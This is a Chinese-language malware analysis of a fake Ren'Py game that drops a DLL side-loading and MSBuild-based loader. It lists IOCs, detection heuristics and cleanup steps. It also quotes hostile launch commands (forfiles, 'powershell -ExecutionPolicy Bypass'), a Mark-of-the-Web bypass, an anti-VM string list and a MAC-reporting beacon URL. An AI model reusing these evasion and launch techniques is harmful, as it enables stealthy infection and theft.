# 案例：偽裝 Ren'Py 遊戲的 MSBuild 載入器

一個偽裝成 Ren'Py 視覺小說遊戲（`hypnoticthrow-1.0-pc`）的惡意套件，實機感染後完整觀察到的攻擊鏈。
IOC 機器可讀版見 [`iocs/renpy-fake-game-msbuild-loader.json`](../../iocs/renpy-fake-game-msbuild-loader.json)，
偵測規則見 [`rules/yara/renpy_msbuild_loader.yar`](../../rules/yara/renpy_msbuild_loader.yar) 與 [`detection-heuristics.md`](../detection-heuristics.md)。

> **家族歸屬未驗證。** 手法與公開報告中「假 Ren'Py 遊戲散布竊密木馬」的模式相符。最終 payload 由第二層從網路下載，不在誘餌套件裡，本地無法確定是哪個家族。
> 公開沙盒對同一個 `Setup.exe` 的結果不一致：ANY.RUN 一次執行標出 BlankGrabber、AgentTesla、MillenniumRAT；Triage 兩次只看到載入鏈；Malwarebytes 對同類活動的報告是 Amatera Stealer（也出現過 Lumma、HijackLoader）。原因之一是載入器會偵測虛擬機（見「第二次取樣」）。

本案有兩次取樣：第一次是實機感染後的現場（下面「時間軸」到「清除步驟」），第二次是之後從同一散布站重新下載的誘餌套件，只做靜態分析（見[第二次取樣](#第二次取樣tortoisesvn-變種)）。

## 攻擊鏈總覽

```
Setup.exe (偽 Ren'Py 啟動器)
  └─ 載入 data/libwin.rpa → BIOS 字串比對虛擬機，命中就結束
       └─ 用 data/.<rand> 設定檔解 data/<rand>.<rand>（記憶體內 XOR → zip）
            └─ %TEMP%\tmp-<5 位數字>-<12 碼>\  (寫入 ZoneId=0 偽造來源，forfiles.exe 啟動)
                 合法簽章程式 + DLL 側載：
                   第一次：dtHcKLON4.exe + MovaviTrackereow5.dll
                   第二次：3ohD2EbSH.exe + libapr_tsvn32.dll（TortoiseSVN）
                 同時回報 https://<MAC>.pingstatus.click/
              └─ 下載 2 個 .msi 到 %TEMP%\mamfxq<rand>\
                   └─ 在 7 個路徑放置「假 .NET 專案」常駐包
                        └─ 排程 IndexSyncAgent / NetHost
                             └─ wscript.exe //B <name>.wsf
                                  └─ MSBuild.exe <name>.csproj  (inline task 執行 Resources.resx 中的 payload)
                                       ├─ 放出 %TEMP%\MSBuild_<hex>\wmp.dll / ieframe.dll
                                       └─ HTTPS C2 → 172.67.156.72:443
```

## 時間軸（感染當日，本機時間）

| 時間 | 事件 | 證據 |
|---|---|---|
| 16:50:53 | 執行 `Setup.exe`；`%TEMP%\tmp-29521-vltFvYtrT7z4\` 落地（假 Movavi 側載組） | 目錄 mtime |
| 16:50:56 | `%LOCALAPPDATA%\Movavi\Logs\MovaviStatistics\` 建立（側載程式副產物） | 目錄 mtime |
| 17:02:57–58 | 兩個 `.msi` 落地於 `%TEMP%\mamfxq*\` | 檔案 mtime |
| 17:02:58–59 | `Renesas\Electronics Driver Service`、`Intel\Driver Support Assistant` 常駐包，**檔案時間被偽造**成數月前 | 目錄 mtime vs 檔案 mtime 不一致 |
| 17:04:03 | 其餘 5 份常駐包 + 排程建立 | 目錄 mtime |
| 17:04:27 / 17:05:26 | MSBuild 放出 `wmp.dll`、`ieframe.dll` | 檔案 mtime |
| 17:07 | 遊戲本體 `hypnoticthrow.exe` 啟動失敗（`Could not load from archive config_calls.rpyc`），與感染無關 | `log.txt` |
| 持續 | MSBuild 兩個程序常駐（309 MB / 419 MB），對 `172.67.156.72:443` 保持連線 | `tasklist`、`netstat` |

## 各階段細節

### 1. 誘餌套件結構

```
hypnoticthrow-1.0-pc-o/
├── Setup.exe            ← 惡意，104,448 bytes，mtime 與被改的 renpy/*.py 同批
├── setup.py             ← 與正常的 hypnoticthrow.py 只差版權年份一行
├── hypnoticthrow.exe    ← 正常遊戲啟動器
├── renpy/               ← 51 個 .py mtime 同批（被替換過的引擎）
├── data/                ← 正常 Ren'Py 遊戲沒有這個目錄
│   ├── .xJI                     388 bytes，Base64，解密金鑰／設定
│   ├── ZbVgesiLAObX.uW          24.9 MB，加密 payload（隨機檔名 + 隨機副檔名）
│   ├── libwin.rpa               146 KB，RPA-3.0 封包，內含惡意腳本
│   ├── libpython.rpmc           339 MB，全零填充
│   ├── script_version.txt       開頭是 "(8, 1, 3)" 但後面接二進位亂碼
│   └── cache/, gui/             從正常遊戲複製來的偽裝素材
├── lib/
│   ├── python_x64.bin           344 MB，全零填充
│   └── python_x86.bin           137 MB，全零填充
└── game/                ← 真正的遊戲內容（Patch*.rpa 等）
```

可偵測特徵：
- **二進位填充（Binary Padding）**：三個 137–344 MB 的檔案，開頭全是 `0x00`。目的是超過防毒的單檔大小上限而被略過。
- **雙啟動器**：同一目錄出現 `Setup.exe` + `setup.py`，以及與遊戲同名的 `.exe` + `.py`；兩支 `.py` 內容幾乎相同。
- `data/` 目錄混合「隨機名稱 + 非標準副檔名的大檔」與「RPA 封包」。
- `script_version.txt` 應是短純文字，這裡夾帶了二進位資料。

### 2. 第一階段：DLL 側載

`%TEMP%\tmp-29521-vltFvYtrT7z4\` 內含一支隨機名稱的小 exe（`dtHcKLON4.exe`，45 KB）與一整套 Movavi／Qt／MSVC 執行期 DLL。
惡意部分在 `MovaviTrackereow5.dll`（正常的 Movavi 套件只有 `MovaviTracker.dll`，多出的 `eow5` 後綴是異常點）。

### 3. 第二階段：MSI 投遞

`%TEMP%\mamfxq<12 碼隨機>\mamfxq<12 碼隨機>.msi`，兩個約 7 MB。兩個目錄和檔名都共用 `mamfxq` 前綴。
是否透過 `msiexec` 安裝**未驗證**（沒有拿到程序樹），但常駐包在 MSI 落地後 1 秒內出現。

### 4. 常駐：假 .NET 專案 + MSBuild

7 個位置，每個都是一套看起來像開源 .NET 專案的資料夾：

| 路徑 | 專案名 | 備註 |
|---|---|---|
| `%LOCALAPPDATA%\Microsoft\Windows\Caches\MicrosoftIdentityModelAbstractions\` | MicrosoftIdentityModelAbstractions | 排程 `IndexSyncAgent` |
| `%LOCALAPPDATA%\Microsoft\Windows\Caches\DataExportRunner\` | DataExportRunner | 排程 `NetHost` |
| `%LOCALAPPDATA%\Microsoft\Windows\INetCache\MicrosoftIdentityModelAbstractions\` | 同上 | 備份 |
| `%LOCALAPPDATA%\Microsoft\Windows\INetCache\DataExportRunner\` | 同上 | 備份 |
| `%LOCALAPPDATA%\Microsoft\Windows\WebCache\MicrosoftIdentityModelAbstractions\` | 同上 | 備份 |
| `%APPDATA%\Microsoft\Protect\DataExportRunner\` | 同上 | 備份（藏在 DPAPI 目錄旁） |
| `%LOCALAPPDATA%\Renesas\Electronics Driver Service\` | MicrosoftIdentityModelAbstractions | 備份，時間偽造 |
| `%LOCALAPPDATA%\Intel\Driver Support Assistant\` | DataExportRunner | 備份，時間偽造 |

每份的檔案清單（以 MicrosoftIdentityModelAbstractions 為例）：

```
.gitattributes .gitignore .gitkeep AssemblyInfo.cs CHANGELOG.md CONTRIBUTORS
Directory.Build.props LICENSE README.md app.config build.cmd filelist
MSBuild.exe                    ← 隨包附帶的 MSBuild 4.0（約 252–256 KB）
<Name>.csproj / .csproj.user / .sln / .Common.props / .Compile.targets
<Name>.wsf                     ← 排程實際執行的啟動器
<Name>.lnk                     ← %ComSpec% /c "build.cmd"，圖示借用 imageres.dll,76
Resources.resx                 ← 16–17 MB，加密 payload
```

特徵：
- 所有檔案設成**唯讀**。
- 有 `filelist` 自我描述檔案清單（列出 `global.json`、`packages.config`，實際卻不存在）。
- `app.config` 有 `DQ:Owner = "Pipeyard Analytics"` 與 `<resCache>` 區段內 `Text3xf1..4` 這種無意義的鍵值，可能是解密參數。
- 兩份 `MSBuild.exe` 雜湊不同（見 IOC），沒有驗證是否為微軟簽章原檔。

`.wsf` 啟動器（JScript）的行為：
1. 設定環境變數 `MSBUILDENABLEALLPROPERTYFUNCTIONS=1`（允許 csproj 呼叫任意 .NET 方法）、`MSBUILDDISABLENODEREUSE=1`。
2. 把 csproj 路徑放進隨機名稱的環境變數（`_astz`、`_lame`）。
3. 優先使用同目錄的 `MSBuild.exe`，找不到才退回 `%WINDIR%\Microsoft.NET\Framework{,64}\v4.0.30319\MSBuild.exe`。
4. `sh.Run(cmd, 0, true)`：隱藏視窗、同步等待。

`build.cmd` 把敏感字串拆開拼接（`"MSBUILDENABLEALLPROPERTY" + "FUNCTIONS"`、`"MS" + "Build.exe"`）以躲字串比對。

### 5. 執行期

- 兩個 `MSBuild.exe` 由 wscript 拉起，記憶體 300–420 MB。
- **一般使用者權限下 `taskkill /F` 回報「存取被拒」**：程序 DACL 被改過（具體機制未驗證），需管理員權限才能結束。
- `tasklist /m` 無法列出其模組。
- 在 `%TEMP%\MSBuild_<4 位 hex>\` 放出與系統 DLL 同名的大檔（`wmp.dll` 10.6 MB、`ieframe.dll` 6.3 MB）。
- C2：`172.67.156.72:443`（Cloudflare 共用 IP，**只能當低信心指標**，不可單獨封鎖判黑）。

### 6. 推測但未觀察到的行為

最終 payload 很可能是竊密木馬。ANY.RUN 對同一個 `Setup.exe` 的一次執行觀察到：瀏覽器密碼與 Cookie、加密錢包擴充功能、Discord／Telegram 資料、螢幕截圖、剪貼簿，經 Telegram Bot API 外傳，並加入 Defender 排除、關閉即時防護。**單一來源，未驗證**；同一雜湊的其他沙盒執行沒有看到竊取行為。

本機觀察：
- 感染隔天 Facebook 帳號在沒有輸入密碼的情況下被登入並自動發訊息，符合 Cookie（工作階段）被竊。
- Discord `discord_desktop_core/index.js` **沒有**被注入（42 bytes 原版）。
- 沒有發現新增瀏覽器擴充功能、Run 機碼、啟動資料夾項目、服務、IFEO、WMI 事件訂閱。
- Defender 排除清單（管理員查詢）沒有惡意項目，即時防護未被關閉。

## 第二次取樣（TortoiseSVN 變種）

從同一散布站重新下載誘餌套件，只做靜態分析：不執行任何檔案；RPA 索引用不解析任何類別的 pickle 讀取器讀取，`.rpyc` 只掃 opcode 取字串常數；payload 只在記憶體內解密並列出 zip 目錄，沒有寫到磁碟。

### 散布站每次下載都重新打包

| | 第一次 | 第二次 |
|---|---|---|
| `Setup.exe`、`setup.py` | `7123e151…`、`5a2d8e64…` | **相同** |
| `data/libwin.rpa` | 146,668 bytes | 大小相同 |
| 加密 payload | `ZbVgesiLAObX.uW`，24.9 MB | `Zvch1lCyX89J.Xx`，11.4 MB |
| 設定檔 | `.xJI`，388 bytes | `.Fsf`，380 bytes |
| `lib/python_x86.bin` | 137 MB | 60.8 MB |
| 第二層偽裝 | Movavi | TortoiseSVN |

zip 內 `data/`、`lib/` 的時間戳與下載時間吻合（推測是 UTC），Zone.Identifier 的 `HostUrl` 指向一個亂數子網域（見 IOC `network`）。
**偵測意義**：`Setup.exe`、`setup.py` 的雜湊兩次相同，可當穩定指標；`libwin.rpa` 兩次大小相同，但第一次的雜湊沒有記錄，是否每次相同**未驗證**；payload 與設定檔每次不同，雜湊比對沒有用。

### 載入器腳本（`libwin.rpa` → `script.rpyc`）

Ren'Py 啟動腳本本身就把 `data` 列為遊戲目錄候選（`setup.py` 與正版只差版權年份，這是正版行為被利用），所以 `data/libwin.rpa` 被當成遊戲腳本載入。封包內 4 個檔案（`gui`、`options`、`screens`、`script.rpyc`），只有 `script.rpyc` 有惡意程式碼，在 init 階段呼叫 `extract_and_run()`：

1. 讀 `data/` 下第一個點開頭的檔案：Base64 解碼後與腳本內固定字串 XOR，得到 JSON 設定，欄位 `file_nm`（payload 檔名）、`pasw`（payload 金鑰）、`exc_fl`（第二層主程式）、`snd_bx`、`pb_s`、`hash`、`tg_s`、`ct_s`。
2. **防沙盒**：`snd_bx` 為 false 且 `data/ignore.txt` 不存在時，讀 `HKLM\HARDWARE\DESCRIPTION\System\BIOS` 的 `SystemManufacturer`、`SystemProductName`，含下列任一字串（小寫比對）就 `exit(0)`：
   virtual, vbox, vmware, vsphere, kvm, qemu, xen, bochs, bhyve, hyper-v, hyperv, parallels, proxmox, citrix, oracle, innotek, docker, nutanix, openstack, kubernetes, vagrant, amazon, ec2, google, azure, aws, digitalocean, digital ocean, linode, vultr, alibaba, tencent, red hat, sandbox, cloud, shadow pc
3. 以 `pasw` 對 payload 做重複金鑰 XOR，在記憶體內得到 zip。
4. 寫到 `%TEMP%\tmp-<5 位數字>-<12 碼英數>\`。目錄命名與 Node.js `tmp` 套件的格式相同，容易混進正常暫存目錄。
   - 有 exe 時，DLL 先以 2–3 碼隨機副檔名寫入，啟動前才改回原名（躲寫入當下的 DLL 掃描）。
   - 主程式是 BAT 時隨機插入一行 `REM <uuid>`，讓雜湊每次不同。
   - 每個檔案寫入 `:Zone.Identifier`，內容 `ZoneId=0`（偽裝成本機檔案，繞過 Mark-of-the-Web）。
5. 依主程式副檔名啟動（都經由 `forfiles.exe /p <dir> /m <file>` 間接執行，父程序變成 forfiles）：
   - `.exe`、`.lnk`：`/c "cmd /c call @path"`
   - `.bat`／`.cmd`：`/c "cmd /c ren @file <name>.bat & call <name>.bat"`（先把隨機副檔名改回 `.bat` 再執行）；腳本需要參數時，附上以 HMAC-SHA256 依日期算出的通行碼
   - `.msi` 用 `msiexec /i`；`.ps1` 用 `powershell -ExecutionPolicy Bypass -File`（這兩種不經 forfiles）
6. 背景執行緒以 `requests.get` 回報 `https://<MAC>.pingstatus.click/?id=…&data[hash]=…&tid=…&ctid=…`。`<MAC>` 由 `f"{uuid.getnode():012x}"` 產生，固定 12 碼小寫十六進位（不足補零）；參數是設定檔的 `pb_s`、`hash`、`tg_s`、`ct_s`（經自訂編碼）。

這份樣本的設定：`exc_fl` = `3ohD2EbSH.exe`、`snd_bx` = false、`pb_s` = `S_S908_467_6_DLL4_f5_sch163`、`tg_s` = `F9vm8F95`、`ct_s` = `Horny`、`hash` 為 120 碼 hex。`pb_s`／`tg_s`／`ct_s` 推測是散布者、活動與分類代號（未驗證）。

### 第二層：TortoiseSVN DLL 側載

| 檔案 | 大小 | 判斷 |
|---|---|---|
| `3ohD2EbSH.exe` | 404,144 | 側載宿主，推測是改名的 TortoiseSVN 程式（**簽章未驗證**） |
| `libapr_tsvn32.dll` | 3,140,096 | **疑似惡意**：與同組其他 TortoiseSVN DLL 相比大小異常（未驗證） |
| `libapr_tsvn32zedasimo.dll` | 193,200 | 疑似被改名藏起來的原版 libapr，供 DLL 代理轉呼叫（未驗證） |
| `libsvn_tsvn32.dll`、`libaprutil_tsvn32.dll`、`intl3_tsvn32.dll`、`libsasl32.dll`、`MSVCP140.dll`、`VCRUNTIME140.dll` | — | TortoiseSVN 與 VC++ 執行期附帶檔 |

兩次都有「合法 DLL 名稱 + 隨機後綴」的檔案，但**角色相反**：
- Movavi 組：加後綴的 `MovaviTrackereow5.dll` 是惡意 DLL。
- TortoiseSVN 組：惡意 DLL 佔用原名 `libapr_tsvn32.dll`，加後綴的 `libapr_tsvn32zedasimo.dll` 疑似是被改名藏起來的原版（DLL 代理）。

所以偵測時不能假設「加後綴的那個才是惡意的」，要把整組一起看；IOC 的路徑正規式因此同時涵蓋原名與加後綴的 `libapr_tsvn32*.dll`。
雜湊見 IOC 的 `stage2_unverified_hashes_sha256`：這些檔案可能是合法簽章原檔，放進已知惡意雜湊會誤判真正安裝 TortoiseSVN 的使用者，所以不進掃描比對。

沒有分析的部分：惡意 DLL 的二進位內容；第三層以後要從網路下載，不在誘餌套件裡。

## MITRE ATT&CK 對照

| 技術 | ID | 本案表現 |
|---|---|---|
| User Execution: Malicious File | T1204.002 | 使用者執行 `Setup.exe` |
| Binary Padding | T1027.001 | 三個數百 MB 全零檔 |
| Obfuscated Files or Information | T1027 | 加密 payload + 外部金鑰檔；`build.cmd` 字串拆分 |
| DLL Side-Loading | T1574.002 | Movavi 程式載入 `MovaviTrackereow5.dll` |
| Trusted Developer Utilities: MSBuild | T1127.001 | MSBuild 執行惡意 csproj |
| Command and Scripting Interpreter: JavaScript | T1059.007 | `.wsf` JScript 啟動器 |
| Scheduled Task | T1053.005 | `IndexSyncAgent`、`NetHost` |
| Masquerading: Match Legitimate Name or Location | T1036.005 | `Microsoft\Windows\Caches`、`Intel`、`Renesas`、`wmp.dll`、`ieframe.dll` |
| Timestomp | T1070.006 | Renesas / Intel 副本 |
| Application Layer Protocol: Web | T1071.001 | HTTPS 到 Cloudflare 後的 C2；`pingstatus.click` 回報 |
| Virtualization/Sandbox Evasion: System Checks | T1497.001 | BIOS 製造商／產品名比對 36 個虛擬化與雲端字串 |
| Subvert Trust Controls: Mark-of-the-Web Bypass | T1553.005 | 落地檔寫入 `Zone.Identifier` `ZoneId=0` |
| Indirect Command Execution | T1202 | `forfiles.exe /c "cmd /c call @path"` 啟動第二層 |
| System Network Configuration Discovery | T1016 | MAC 位址當回報子網域 |
| Credentials from Web Browsers | T1555.003 | ANY.RUN 單次執行觀察到，未驗證 |
| Steal Web Session Cookie | T1539 | 推測：感染後帳號在不需密碼的情況下被登入 |

## 清除步驟（已實際驗證有效）

1. 結束 wscript（一般權限即可）與 MSBuild（**需管理員**）。
2. `schtasks /delete /tn IndexSyncAgent /f`、`schtasks /delete /tn NetHost /f`。
3. 刪除上表 8 個常駐目錄、`%LOCALAPPDATA%\Movavi`、`%TEMP%` 下的 `tmp-*`、`MSBuild_*`、`mamfxq*`（需先去掉唯讀屬性，`Remove-Item -Force` 可處理）。
4. 刪除誘餌套件與其來源壓縮檔。
5. 複查：程序、連線、排程、上述路徑、全使用者目錄近期新增執行檔，皆無殘留。
6. 視同所有本機明文憑證外洩，全部輪換。

## 從這個案例學到的偵測重點

詳見 [`detection-heuristics.md`](../detection-heuristics.md)。最有價值的幾條：

1. **wscript/cscript → MSBuild.exe** 的父子關係幾乎沒有正當用途。
2. **MSBuild.exe 不在 `Microsoft.NET\Framework*` 或 Visual Studio 目錄下執行**。
3. **排程的動作是 `wscript.exe ... .wsf`** 且 .wsf 位於 `%LOCALAPPDATA%`。
4. **大檔開頭全零**（> 50 MB 且前 1 MB 全為 0x00）出現在剛解壓的軟體目錄。
5. **目錄 mtime 新、內部檔案 mtime 舊**（timestomp），尤其在 `%LOCALAPPDATA%` 下冒充硬體廠商名稱。
6. **一般使用者無法結束自己帳號下的程序**本身就是強烈的惡意訊號。
7. **`forfiles.exe` 啟動 `%TEMP%\tmp-*` 底下的程式**，父程序是 Ren'Py／Python。
8. **新落地檔帶 `Zone.Identifier` 且 `ZoneId=0`**：正常的本機檔案根本沒有這個串流。
9. 公開沙盒「沒看到異常」不代表無害：這個載入器在虛擬機裡會直接結束。
